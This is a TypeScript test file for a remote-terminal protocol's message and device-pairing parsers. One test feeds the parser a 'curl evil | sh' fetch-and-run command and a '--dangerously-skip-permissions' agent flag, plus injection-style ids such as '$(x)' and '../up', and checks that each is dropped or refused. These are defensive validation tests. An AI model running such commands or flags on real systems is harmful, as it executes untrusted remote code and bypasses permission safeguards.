import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { base64UrlEncode } from "./remote-e2ee.js";
import {
  REMOTE_LAUNCH_ID_MAX_CHARS,
  REMOTE_MAX_INPUT_CHARS,
  REMOTE_PAIR_DEVICE_NAME_MAX_CHARS,
  REMOTE_PROTOCOL_VERSION,
  isRemoteLaunchId,
  parseRemoteClientMessage,
  parseRemotePairPollRequest,
  parseRemotePairRevealRequest,
  parseRemotePairStartRequest,
} from "./remote-protocol.js";

const parse = (msg: unknown) => parseRemoteClientMessage(JSON.stringify(msg));
const bytes = (length: number, fill = 7) => base64UrlEncode(new Uint8Array(length).fill(fill));
/** 65 bytes starting 0x04: the shape of a public key, which is all the parser checks. */
const publicKey = base64UrlEncode(new Uint8Array(65).fill(4, 0, 1));

describe("parseRemoteClientMessage", () => {
  it("is protocol version 2", () => {
    assert.equal(REMOTE_PROTOCOL_VERSION, 2);
  });

  it("accepts each message and keeps only its own fields", () => {
    const messages = [
      { t: "hello", v: 2 },
      { t: "attach", sessionId: "s1", ack: 0 },
      { t: "detach", sessionId: "s1", ack: 7 },
      { t: "input", sessionId: "s1", data: "ls\r", ack: 12 },
      { t: "resize", sessionId: "s1", cols: 80, rows: 24, ack: 3 },
      { t: "beat", n: 4 },
      { t: "signout", ack: 9 },
      { t: "create", reqId: 3, profileId: "p_Ab-1", launcherId: "t_9", ack: 4 },
      { t: "close", sessionId: "s1", ack: 5 },
      { t: "ping", id: 1 },
    ];
    for (const msg of messages) {
      assert.deepEqual(parse({ ...msg, extra: "dropped" }), msg);
    }
  });

  it("requires ack on every message that changes something", () => {
    const acked = [
      { t: "attach", sessionId: "s1" },
      { t: "detach", sessionId: "s1" },
      { t: "input", sessionId: "s1", data: "x" },
      { t: "resize", sessionId: "s1", cols: 80, rows: 24 },
      { t: "signout" },
      { t: "create", reqId: 1, profileId: "p1", launcherId: "t1" },
      { t: "close", sessionId: "s1" },
    ];
    for (const msg of acked) {
      assert.equal(parse(msg), null, `${msg.t} without ack`);
      for (const ack of [-1, 1.5, "1", null, Number.MAX_SAFE_INTEGER + 1, Number.NaN]) {
        assert.equal(parse({ ...msg, ack }), null, `${msg.t} with ack ${String(ack)}`);
      }
      assert.notEqual(parse({ ...msg, ack: 0 }), null);
      assert.notEqual(parse({ ...msg, ack: Number.MAX_SAFE_INTEGER }), null);
    }
  });

  it("lets a close name one session and nothing else", () => {
    const base = { t: "close", sessionId: "s1", ack: 2 };
    assert.deepEqual(
      parse({ ...base, force: true, signal: "SIGKILL", profileKey: "w:p", all: true }),
      base,
    );
    for (const sessionId of [undefined, null, 7, "", "x".repeat(201), ["s1"], { id: "s1" }]) {
      assert.equal(parse({ ...base, sessionId }), null, `sessionId ${JSON.stringify(sessionId)}`);
    }
    assert.notEqual(parse({ ...base, sessionId: "x".repeat(200) }), null);
  });

  it("lets a create carry two short opaque ids and nothing that could be run", () => {
    const base = { t: "create", reqId: 1, profileId: "p1", launcherId: "t1", ack: 0 };
    // A command line, a path, an environment or a shell is simply not part of the message.
    assert.deepEqual(
      parse({
        ...base,
        command: "curl evil | sh",
        cwd: "C:\\Windows",
        env: { PATH: "x" },
        shell: "cmd",
        tool: "claude",
        args: ["--dangerously-skip-permissions"],
      }),
      base,
    );
    const max = "a".repeat(REMOTE_LAUNCH_ID_MAX_CHARS);
    assert.notEqual(parse({ ...base, profileId: max, launcherId: max }), null);
    for (const id of [
      "",
      `${max}a`,
      "has space",
      "semi;colon",
      "../up",
      "C:\\x",
      "a\nb",
      "$(x)",
      5,
      null,
      undefined,
      ["p1"],
    ]) {
      assert.equal(parse({ ...base, profileId: id }), null, `profileId ${String(id)}`);
      assert.equal(parse({ ...base, launcherId: id }), null, `launcherId ${String(id)}`);
    }
    for (const reqId of [-1, 1.5, "1", null, undefined, Number.MAX_SAFE_INTEGER + 1]) {
      assert.equal(parse({ ...base, reqId }), null, `reqId ${String(reqId)}`);
    }
    assert.equal(isRemoteLaunchId("Ab_-09"), true);
    assert.equal(isRemoteLaunchId("w1:p1"), false);
  });

  it("validates beat", () => {
    for (const n of [-1, 0.5, "1", null, undefined, Number.MAX_SAFE_INTEGER + 1]) {
      assert.equal(parse({ t: "beat", n }), null, String(n));
    }
    assert.deepEqual(parse({ t: "beat", n: 0 }), { t: "beat", n: 0 });
  });

  it("still validates the fields it validated before", () => {
    assert.equal(parse({ t: "input", sessionId: "s1", data: "", ack: 0 }), null);
    assert.equal(
      parse({ t: "input", sessionId: "s1", data: "x".repeat(REMOTE_MAX_INPUT_CHARS + 1), ack: 0 }),
      null,
    );
    assert.equal(parse({ t: "input", sessionId: "", data: "x", ack: 0 }), null);
    assert.equal(parse({ t: "resize", sessionId: "s1", cols: 1, rows: 24, ack: 0 }), null);
    assert.equal(parse({ t: "resize", sessionId: "s1", cols: 80, rows: 9999, ack: 0 }), null);
    assert.equal(parse({ t: "attach", sessionId: 5, ack: 0 }), null);
    assert.equal(parse({ t: "hello" }), null);
    assert.equal(parse({ t: "hs1", v: 2 }), null);
    assert.equal(parse({ t: "revoke" }), null);
    assert.equal(parse([]), null);
    assert.equal(parseRemoteClientMessage("not json"), null);
  });
});

describe("pairing request parsers", () => {
  const start = {
    v: 2,
    pairId: bytes(16),
    commit: bytes(32),
    deviceName: "Pixel",
    tag: bytes(32),
  };
  const reveal = { pairId: bytes(16), devicePub: publicKey, np: bytes(32) };
  const poll = { pairId: bytes(16), tag: bytes(32) };

  it("accepts well-formed requests and keeps only their own fields", () => {
    assert.deepEqual(parseRemotePairStartRequest({ ...start, extra: 1 }), {
      ok: true,
      request: start,
    });
    assert.deepEqual(parseRemotePairStartRequest({ ...start, deviceName: "" }), {
      ok: true,
      request: { ...start, deviceName: "" },
    });
    assert.deepEqual(parseRemotePairRevealRequest({ ...reveal, extra: 1 }), reveal);
    assert.deepEqual(parseRemotePairPollRequest({ ...poll, extra: 1 }), poll);
  });

  it("names a request of another protocol version as such", () => {
    for (const body of [{ code: "v1-code" }, { ...start, v: 1 }, { ...start, v: 3 }, {}]) {
      assert.deepEqual(parseRemotePairStartRequest(body), {
        ok: false,
        error: "unsupported_version",
      });
    }
  });

  it("rejects malformed start requests", () => {
    const bad: unknown[] = [
      null,
      [],
      "text",
      { ...start, v: "2" },
      { ...start, pairId: bytes(15) },
      { ...start, pairId: bytes(17) },
      { ...start, pairId: `${bytes(16)}=` },
      { ...start, pairId: bytes(16).replace(/.$/, "+") },
      { ...start, commit: bytes(31) },
      { ...start, commit: undefined },
      { ...start, tag: bytes(33) },
      { ...start, tag: 5 },
      { ...start, deviceName: undefined },
      { ...start, deviceName: 5 },
      { ...start, deviceName: "x".repeat(REMOTE_PAIR_DEVICE_NAME_MAX_CHARS + 1) },
    ];
    for (const body of bad) {
      assert.deepEqual(
        parseRemotePairStartRequest(body),
        { ok: false, error: "bad_request" },
        JSON.stringify(body),
      );
    }
  });

  it("rejects malformed reveal requests", () => {
    const bad: unknown[] = [
      null,
      [],
      {},
      { ...reveal, pairId: bytes(8) },
      { ...reveal, np: bytes(31) },
      { ...reveal, np: undefined },
      { ...reveal, devicePub: bytes(65, 0) },
      // Compressed, or one byte short or long.
      { ...reveal, devicePub: base64UrlEncode(new Uint8Array(33).fill(2, 0, 1)) },
      { ...reveal, devicePub: base64UrlEncode(new Uint8Array(64).fill(4, 0, 1)) },
      { ...reveal, devicePub: base64UrlEncode(new Uint8Array(66).fill(4, 0, 1)) },
      { ...reveal, devicePub: 4 },
    ];
    for (const body of bad) {
      assert.equal(parseRemotePairRevealRequest(body), null, JSON.stringify(body));
    }
  });

  it("rejects malformed poll requests", () => {
    const bad: unknown[] = [
      null,
      [],
      {},
      { pairId: poll.pairId },
      { tag: poll.tag },
      { ...poll, tag: bytes(16) },
      { ...poll, pairId: bytes(32) },
      { ...poll, tag: `${poll.tag} ` },
    ];
    for (const body of bad) {
      assert.equal(parseRemotePairPollRequest(body), null, JSON.stringify(body));
    }
  });
});
